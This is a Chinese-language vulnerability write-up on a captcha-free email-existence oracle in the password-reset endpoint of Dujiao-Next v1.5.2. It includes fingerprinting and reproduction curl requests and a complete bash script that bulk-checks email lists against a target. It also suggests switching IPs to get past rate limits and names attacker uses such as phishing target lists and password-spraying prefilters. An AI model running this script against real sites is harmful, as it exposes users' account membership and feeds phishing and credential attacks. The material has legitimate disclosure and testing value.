# Dujiao-Next 玩家端找回密码 —— 免验证码邮箱存在性枚举

## 0. 指纹与版本
```bash
curl -sk --noproxy '*' 'https://<TARGET>/api/v1/public/config'
# → {"status_code":0,"msg":"success","data":{...,"app_version":"v1.5.2"}}
```
判定 Dujiao-Next：统一信封 `{"status_code":N,"msg":"...","data":{"request_id":"..."}}`，
玩家端认证路由前缀 `/api/v1/auth/*`（管理端为 `/api/v1/admin/*`）。

## 1. 成因（源码级）
`internal/modules/identity/userauth/application/profile.go` → `ResetPassword` 的执行顺序：

```
normalize(email)          // 去空格/小写
checkPasswordPolicy(new_password)   // 不合策略 → 400 密码强度不足
GetByEmail(email)         // nil → ErrNotFound → 404 用户不存在
verifyCode(code)          // 错 → 400 验证码错误
```

`user_password_handler` 注册 Reset 路由时只挂 `authRateLimit`，**未挂 captcha/Turnstile 中间件**，
所以匿名者不用过人机验证即可触达「用户是否存在」这一分支。

关键点：这是**业务码差分**，不是 HTTP 码差分 —— 两次响应都是 HTTP 200。

## 2. 最小复现（双基线）
```bash
# 阳性：已注册邮箱（用自己注册的账号，别用他人邮箱做闭包验证）
curl -s --noproxy '*' -X POST 'https://<TARGET>/api/v1/auth/forgot-password' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<已注册邮箱>","code":"000000","new_password":"Aa123456!01ot"}'
# HTTP 200
# {"status_code":400,"msg":"验证码错误","data":{"request_id":"..."}}

# 阴性：未注册邮箱
curl -s --noproxy '*' -X POST 'https://<TARGET>/api/v1/auth/forgot-password' \
  -H 'Content-Type: application/json' \
  -d '{"email":"nobody-zz9q7x4k2m@<你的域名>","code":"000000","new_password":"Aa123456!01ot"}'
# HTTP 200
# {"status_code":404,"msg":"用户不存在","data":{"request_id":"..."}}
```
两态稳定复现即 oracle 成立。该端点**不会真的发出重置邮件**（verifyCode 先失败、且无侧效应）。

## 3. 批量枚举脚本
```bash
#!/usr/bin/env bash
# enum.sh <target> <email_list>
T=$1; L=$2
while read -r E; do
  [ -z "$E" ] && continue
  R=$(curl -s --noproxy '*' -X POST "https://$T/api/v1/auth/forgot-password" \
        -H 'Content-Type: application/json' \
        -d "{\"email\":\"$E\",\"code\":\"000000\",\"new_password\":\"Aa123456!01ot\"}")
  SC=$(printf '%s' "$R" | sed -n 's/.*"status_code":\([0-9]*\).*/\1/p')
  case "$SC" in
    400) echo "$E,REGISTERED" ;;
    404) echo "$E,NOT_FOUND" ;;
    429) echo "$E,RATE_LIMITED" ;;
    *)   echo "$E,OTHER:$R" ;;
  esac
  sleep 3
done < "$L"
```
限流：`authRateLimit` 约 20 次 / 300s / IP，按 IP 计。超限换出口或降频；
不要对同一邮箱反复打（计数累积且无意义）。

## 4. 判定表
| body status_code | msg | 含义 |
|---|---|---|
| 400 | 验证码错误 | 邮箱**已注册**（已过存在性检查，卡在验码） |
| 404 | 用户不存在 | 邮箱**未注册** |
| 400 | 密码强度不足 / 密码… | payload 不合策略，先修 new_password |
| 400 | 人机验证失败 / captcha | 该版本路由挂了 Turnstile，本 oracle 不适用 |
| 429 / 5xx | 操作频繁等 | 限流，换 IP/降频 |

## 5. 影响边界（别越界报）
- 可直接：匿名批量判定任意邮箱是否为站内注册用户 → 定向钓鱼名单、凭据复用/密码喷洒预筛、写死字典收敛。
- 不能直接：重置他人密码。reset 码为 6 位 CSPRNG、每码 5 次尝试、60s 发送间隔、且发送环节有 Turnstile 硬门禁 —— 暴力破解不可行（实测证否）。
- 同类补充：`/api/v1/auth/register` 的「邮箱已被注册」也是同类 oracle，但通常带 Turnstile，优先用本接口。

## 6. 复现失败排查
1. 先确认版本与路由：`grep -o 'api/v1/auth/[a-z/-]*'` 抓前端 bundle；不同 minor 版可能改名为 `/api/v1/user/forgot-password`。
2. 先跑双基线：只有「已注册=400 / 未注册=404」同时成立才算命中；若两者都是 400，说明该版本 verifyCode 提前，oracle 不成立。
3. 若返回 404 但 msg 不是「用户不存在」，看是否走的是不同 vhost / 默认站点（源站直连时用 `--resolve` 对齐 SNI 与 Host）。
4. 有系统代理时务必 `--noproxy '*'`，否则代理错误页会被误判为 OTHER。